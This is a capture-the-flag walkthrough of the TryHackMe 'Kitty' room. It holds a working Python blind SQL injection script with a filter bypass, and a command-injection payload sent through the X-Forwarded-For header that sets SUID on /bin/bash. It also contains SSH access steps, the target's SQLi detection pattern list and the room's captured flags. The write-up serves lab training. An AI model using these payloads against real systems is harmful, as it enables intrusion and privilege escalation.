---
tags:
  - CTF
  - TryHackMe
  - writeup
  - SQLi
  - log-injection
  - command-injection
  - blind-sqli
  - boot-to-root
difficulty: Medium
platform: TryHackMe
date: 2026-03-22
status: Pwned ✅
flags:
  user: THM{31e606998972c3c6baae67bab463b16a}
  root: THM{581bfc26b53f2e167a05613eecf039bb}
---

# Kitty — TryHackMe

> *Map? Where we are going, we don't need maps.*

*This room is dedicated to the room creator's brother's cat, Kitty, who passed away on October 4th, 2022 after 13 years as part of the family. 🐱*

## Summary

Kitty is a web exploitation challenge involving blind SQL injection, log poisoning via the `X-Forwarded-For` header, and command injection through an insecure shell script. The key insight is recognizing that the application's SQLi detection mechanism itself becomes the attack vector — injected IP values are written to a log file that a root-owned script executes unsanitized.

**Key techniques:** Boolean blind SQLi → credential extraction → SSH → log poisoning via X-Forwarded-For → command injection via insecure shell script → SUID privesc

---

## Recon

### Nmap

```bash
nmap -sV -p- --min-rate 5000 10.66.132.26
```

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13
80/tcp open  http    Apache httpd 2.4.41
```

**Key observations:**
- `PHPSESSID` cookie without `httponly` flag
- Login page with register functionality
- PHP backend

---

## Phase 1 — Web Application Enumeration

### Application Structure

```bash
gobuster dir -u http://10.66.132.26 -w /usr/share/wordlists/dirb/common.txt -x php
```

```
config.php    (200, 1 byte)
index.php     (200)
register.php  (200)
logout.php    (302)
welcome.php   (302)
```

`config.php` returns a single blank character — server-side DB config with no visible output.

### Registration & Login Flow

- Register requires `username` (alphanumeric + underscores only), `password`, `confirm_password`
- Login at `index.php` — no client-side validation on username field
- Welcome page at `welcome.php` — generic, does not reflect username

---

## Phase 2 — SQL Injection Detection & Log Poisoning Discovery

### SQLi Detection

Testing login fields revealed the app detects SQL injection attempts:

```bash
curl -X POST http://10.66.132.26/index.php \
  -d "username=admin&password=' OR 1=1-- -"
# Response: "SQL Injection detected. This incident will be logged!"
```

### Source Code Analysis (obtained post-exploitation)

```php
$evilwords = ["/sleep/i", "/0x/i", "/\*\*/", "/-- [a-z0-9]{4}/i", "/ifnull/i", "/ or /i"];
foreach ($evilwords as $evilword) {
    if (preg_match($evilword, $username) || preg_match($evilword, $password)) {
        echo 'SQL Injection detected. This incident will be logged!';
        $ip = $_SERVER['HTTP_X_FORWARDED_FOR'];  // ← logs X-Forwarded-For header
        $ip .= "\n";
        file_put_contents("/var/www/development/logged", $ip);
        die();
    }
}
```

**Critical finding:** The app logs the `X-Forwarded-For` header (not User-Agent) to `/var/www/development/logged` when SQLi is detected.

---

## Phase 3 — Boolean Blind SQLi

### Bypass the Filter

The filter blocks: `sleep`, `0x`, `/**/`, `-- [a-z0-9]{4}`, `ifnull`, ` or `

Using `;-- -` as comment and `UNION SELECT` avoids all filters.

### Custom Enumeration Script

Response size `618` = successful query (redirect to welcome), anything else = failure.

```python
import requests

probe = '+-{}(), abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_'
url = 'http://kitty.thm/index.php'
headers = {'Host': 'kitty.thm', 'Content-Type': 'application/x-www-form-urlencoded'}

result = ''
while True:
    for elem in probe:
        query = "' UNION SELECT 1,2,3,4 WHERE database() LIKE '{sub}%';-- -".format(sub=result+elem)
        data = {'username': query, 'password': '123456'}
        response = requests.post(url, headers=headers, data=data, allow_redirects=True)
        if len(response.content) == 618:
            result += elem
            break
        if elem == probe[-1]:
            print(result)
            exit()
        print(result+elem, end='\r')
```

### Results

| Target | Query | Result |
|--------|-------|--------|
| Database | `database() LIKE '{sub}%'` | `mywebsite` |
| Table | `FROM information_schema.tables WHERE table_schema='mywebsite'` | `siteusers` |
| Admin user | `FROM siteusers WHERE username NOT IN ('hacker',...)` | `kitty` |
| Password (case-insensitive) | `password LIKE '{sub}%'` | `l0ng_liv3_kitty` (wrong case) |
| Password (case-sensitive) | `password LIKE BINARY '{sub}%'` | correct value |

> [!important] Case-sensitive passwords
> MySQL's `LIKE` is case-insensitive by default. Always use `LIKE BINARY` when extracting passwords to get exact case. The password `l0ng_liv3_kitty` extracted without BINARY had incorrect capitalization and failed authentication.

---

## Phase 4 — SSH Access & User Flag

```bash
ssh kitty@10.66.132.26
# password: [extracted via BINARY SQLi]
```

```bash
cat ~/user.txt
# THM{31e606998972c3c6baae67bab463b16a}
```

---

## Phase 5 — Privilege Escalation

### Log Checker Script

```bash
cat /opt/log_checker.sh
```

```sh
#!/bin/sh
while read ip;
do
  /usr/bin/sh -c "echo $ip >> /root/logged";
done < /var/www/development/logged
cat /dev/null > /var/www/development/logged
```

**Vulnerability:** `$ip` is unquoted in `sh -c "echo $ip"` — any shell metacharacters in the log file execute as root.

### Virtual Host Discovery

```bash
apache2ctl -S
```

```
127.0.0.1:8080    localhost  (/etc/apache2/sites-enabled/dev_site.conf)
*:80              ip-10-66-132-26.ec2.internal
```

**Critical finding:** The development site runs on `127.0.0.1:8080` (localhost only). This is the app that writes to `/var/www/development/logged`. Port 80 is the public site.

### Command Injection via X-Forwarded-For

The dev site on port 8080 writes `X-Forwarded-For` to the log file. Sending a command injection payload via that header:

```bash
curl -s -X POST http://127.0.0.1:8080/index.php \
  -H "X-Forwarded-For: ;chmod 4755 /bin/bash;" \
  -d "username=admin&password=sleep(1)"
```

When `log_checker.sh` runs as root it executes:
```sh
sh -c "echo ;chmod 4755 /bin/bash; >> /root/logged"
```

The semicolons break out of `echo` and execute `chmod 4755 /bin/bash` as root.

```bash
# Wait for script to execute, then:
ls -la /bin/bash
# -rwsr-xr-x 1 root root ...

/bin/bash -p
id
# uid=1000(kitty) gid=1000(kitty) euid=0(root)

cat /root/root.txt
# THM{581bfc26b53f2e167a05613eecf039bb}
```

---

## Flags

- `user.txt`: `THM{31e606998972c3c6baae67bab463b16a}`
- `root.txt`: `THM{581bfc26b53f2e167a05613eecf039bb}`

---

## Full Attack Chain

```
Nmap → port 80 PHP login + port 22 SSH
        ↓
Register account → test SQLi → "SQL Injection detected. This incident will be logged!"
        ↓
Boolean blind SQLi (UNION SELECT, filter bypass with ;-- -)
        ↓
Enumerate: mywebsite → siteusers → kitty user
        ↓
BINARY case-sensitive password extraction → valid credentials
        ↓
SSH as kitty → user.txt
        ↓
/opt/log_checker.sh reads /var/www/development/logged → sh -c "echo $ip" as root
        ↓
apache2ctl -S → dev site on 127.0.0.1:8080 writes X-Forwarded-For to logged
        ↓
curl to 127.0.0.1:8080 with X-Forwarded-For: ;chmod 4755 /bin/bash;
        ↓
/bin/bash -p → euid=0(root) → root.txt ✅
```

---

## Lessons Learned

**The detection mechanism IS the vulnerability.** The SQLi logger wrote attacker-controlled input (`X-Forwarded-For`) directly to a file that root executed. The defensive feature became the attack surface.

**Always check `X-Forwarded-For`** — apps often trust this header for logging real client IPs behind proxies. It's rarely sanitized and frequently logged or stored.

**`LIKE BINARY` for password extraction** — standard `LIKE` in MySQL is case-insensitive. Always use `BINARY` when extracting passwords via blind SQLi or you'll get the wrong case and authentication will fail.

**`apache2ctl -S`** — reveals all virtual hosts including internal-only ones. Finding the dev site on port 8080 was the key pivot that made the exploit possible. Always check vhost config when you have shell access.

**Unquoted variables in shell scripts** — `sh -c "echo $ip"` with an unquoted variable is textbook command injection. Any semicolon or backtick in `$ip` breaks out of echo and executes arbitrary commands.

**Filter bypass approach** — the SQLi filter blocked `-- [a-z0-9]{4}` but not `;-- -`, blocked ` or ` but not `UNION SELECT`. Always analyze the exact regex patterns and find gaps rather than assuming filters are comprehensive.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap -sV` | Service enumeration |
| `gobuster` | Directory/file discovery |
| Custom Python script | Boolean blind SQLi enumeration |
| `apache2ctl -S` | Virtual host discovery |
| `curl` | HTTP requests + header injection |

---

*TryHackMe — Kitty | Pwned 2026-03-22*
